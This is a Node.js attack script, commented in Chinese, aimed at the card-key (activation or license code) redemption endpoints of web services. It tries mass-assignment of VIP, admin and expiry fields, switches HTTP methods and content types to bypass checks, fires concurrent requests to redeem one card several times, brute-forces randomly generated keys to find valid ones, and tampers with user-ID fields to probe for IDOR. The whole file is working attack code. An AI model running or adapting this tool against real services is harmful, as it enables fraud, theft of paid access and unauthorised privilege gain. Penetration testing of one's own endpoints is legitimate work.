#!/usr/bin/env node
// cardkey_scan.mjs — 服务端卡密接口专项测试：参数篡改/批量赋值、方法&内容类型切换、竞态重放、卡密枚举、IDOR
// 用法: node tools/attacks/cardkey_scan.mjs <url> [--card TEST-0000-0000-0000] [--field card] [--concurrency 20] [--enum-count 50] [--json]
const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36";
const args = process.argv.slice(2);
const url = args.find((a) => !a.startsWith("--"));
const jsonMode = args.includes("--json");
const opt = (n, d) => { const i = args.indexOf(n); return i >= 0 ? (args[i + 1] || d) : d; };
if (!url) { console.error("用法: node tools/attacks/cardkey_scan.mjs <url> [--card XXXX-XXXX-XXXX-XXXX] [--field card] [--concurrency 20] [--enum-count 50] [--idor-field userId] [--json]"); process.exit(2); }
const CARD = opt("--card", "TEST-0000-0000-0000");
const FIELD = opt("--field", "card");
const CONC = Math.max(2, Number(opt("--concurrency", "20")) || 20);
const ENUM_N = Math.max(0, Number(opt("--enum-count", "50")) || 50);
const PATTERN = opt("--pattern", "XXXX-XXXX-XXXX-XXXX");
const CHARSET = opt("--charset", "digits");
const IDOR_FIELD = opt("--idor-field", "");

function isSuccess(status, text) {
  if (status < 200 || status >= 300) return false;
  let j = null; try { j = JSON.parse(text); } catch {}
  if (j && typeof j === "object") {
    const v = j.data && typeof j.data === "object" ? j.data : j;
    if (v.success === true || v.ok === true || v.valid === true || v.vip === true || v.isVip === true || v.is_vip === true || v.role === "admin" || v.status === 1 || v.code === 0 || v.code === "0" || v.code === "OK" || v.code === "SUCCESS") return true;
    if (j.valid === true) return true;
    if (typeof v.expireAt === "number" && v.expireAt > 0 && v.vip) return true;
    // success:false 明确失败优先
    if (j.success === false || (j.code !== undefined && j.code !== 0 && j.code !== "0" && j.code !== "200" && j.code !== 200)) return false;
  }
  return /("success"\s*:\s*true|"valid"\s*:\s*true|"vip"\s*:\s*true|激活成功|验证成功|已激活|授权成功)/i.test(text);
}
async function req(urlStr, init = {}) {
  const ctl = new AbortController();
  const timer = setTimeout(() => ctl.abort(), 12000);
  try {
    const res = await fetch(urlStr, { ...init, headers: { "user-agent": UA, ...(init.headers || {}) }, signal: ctl.signal });
    const text = await res.text();
    return { status: res.status, text, success: isSuccess(res.status, text), snippet: text.replace(/\s+/g, " ").slice(0, 140) };
  } catch (e) { return { status: 0, text: "", success: false, snippet: String(e.message || e) }; }
  finally { clearTimeout(timer); }
}
const baseBody = { [FIELD]: CARD };
const baseline = await req(url, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(baseBody) });
const findings = [];
const out = { url, card: CARD, field: FIELD, baseline, tamper: [], methods: [], race: null, enum: null, idor: null, findings };

// 1) 参数篡改 / 批量赋值
const extras = [{ isVip: true }, { vip: true }, { role: "admin" }, { level: 999 }, { expireAt: 9999999999999 }, { status: 1 }, { count: 1 }, { limit: 999 }, { cardType: "forever" }];
for (const ex of extras) {
  const r = await req(url, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ ...baseBody, ...ex }) });
  out.tamper.push({ extra: ex, status: r.status, success: r.success, snippet: r.snippet });
  if (r.success && !baseline.success) findings.push({ type: "mass-assignment", extra: ex, status: r.status, snippet: r.snippet });
}
// 2) 方法 / 内容类型切换
const methodTries = [
  ["GET-query", () => req(url + (url.includes("?") ? "&" : "?") + encodeURIComponent(FIELD) + "=" + encodeURIComponent(CARD), { method: "GET" })],
  ["PUT-json", () => req(url, { method: "PUT", headers: { "content-type": "application/json" }, body: JSON.stringify(baseBody) })],
  ["PATCH-json", () => req(url, { method: "PATCH", headers: { "content-type": "application/json" }, body: JSON.stringify(baseBody) })],
  ["POST-form", () => req(url, { method: "POST", headers: { "content-type": "application/x-www-form-urlencoded" }, body: FIELD + "=" + encodeURIComponent(CARD) })],
  ["POST-text", () => req(url, { method: "POST", headers: { "content-type": "text/plain" }, body: JSON.stringify(baseBody) })],
];
for (const [name, fn] of methodTries) {
  const r = await fn();
  out.methods.push({ name, status: r.status, success: r.success, snippet: r.snippet });
  if (r.success && !baseline.success) findings.push({ type: "method-bypass", method: name, status: r.status, snippet: r.snippet });
}
// 3) 竞态：同一卡密并发 N 次
const raceRes = await Promise.all(Array.from({ length: CONC }, () => req(url, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(baseBody) })));
const okCount = raceRes.filter((r) => r.success).length;
out.race = { sent: CONC, success: okCount, statuses: raceRes.slice(0, 5).map((r) => r.status) };
if (okCount >= 2) findings.push({ type: "race-redeem", sent: CONC, successCount: okCount, detail: "same card accepted " + okCount + " times concurrently" });
else if (okCount === 1) findings.push({ type: "single-success", sent: CONC, successCount: 1, detail: "card accepted once" });
// 4) 卡密枚举（格式字典）
if (ENUM_N > 0) {
  const pool = CHARSET === "alnum" ? "ABCDEFGHJKLMNPQRSTUVWXYZ23456789" : "0123456789";
  const gen = () => PATTERN.replace(/X/g, () => pool[Math.floor(Math.random() * pool.length)]);
  const rows = []; const sigs = {};
  for (let i = 0; i < ENUM_N; i += 1) {
    const cand = gen();
    const r = await req(url, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ [FIELD]: cand }) });
    const sig = r.status + "|" + r.text.length + "|" + (r.success ? "s" : "f");
    sigs[sig] = (sigs[sig] || 0) + 1;
    rows.push({ card: cand, status: r.status, success: r.success, len: r.text.length, snippet: r.snippet, sig });
    if (r.success) findings.push({ type: "valid-card", card: cand, status: r.status, snippet: r.snippet });
  }
  const mostCommon = Object.entries(sigs).sort((a, b) => b[1] - a[1])[0] || ["", 0];
  const baseSig = baseline.status + "|" + baseline.text.length + "|" + (baseline.success ? "s" : "f");
  const anomalies = rows.filter((r) => r.sig !== baseSig || (r.success && !baseline.success)).slice(0, 20);
  out.enum = { tried: ENUM_N, pattern: PATTERN, charset: CHARSET, baselineSig: baseSig, signatures: sigs, anomalies };
  if (anomalies.length) findings.push({ type: "card-enum-diff", anomalies: anomalies.length, detail: "responses differ from baseline signature " + baseSig, sample: anomalies[0] && anomalies[0].card });
}
// 5) IDOR（可选：改 body 中的用户/订单字段）
if (IDOR_FIELD) {
  out.idor = [];
  for (const v of [1, 2, 3, 0, -1]) {
    const r = await req(url, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ ...baseBody, [IDOR_FIELD]: v }) });
    out.idor.push({ value: v, status: r.status, success: r.success, snippet: r.snippet });
    if (r.success && !baseline.success) findings.push({ type: "idor", field: IDOR_FIELD, value: v, status: r.status, snippet: r.snippet });
  }
}
out.verdict = findings.length ? "cardkey-vuln-found" : "no-finding";
if (jsonMode) console.log(JSON.stringify(out, null, 2));
else {
  console.log(`CARDKEY-SCAN ${url} field=${FIELD} baseline=${baseline.status}/${baseline.success} findings=${findings.length}`);
  console.log(`  tamper: ${out.tamper.filter((t) => t.success).map((t) => JSON.stringify(t.extra)).join(",") || "none"}`);
  console.log(`  methods: ${out.methods.filter((m) => m.success).map((m) => m.name).join(",") || "none"}`);
  console.log(`  race: ${okCount}/${CONC}  enum: ${out.enum ? out.enum.tried : 0} tried  idor: ${out.idor ? out.idor.length : 0}`);
  for (const f of findings.slice(0, 12)) console.log(`  [HIT] ${f.type} ${JSON.stringify(f).slice(0, 160)}`);
}
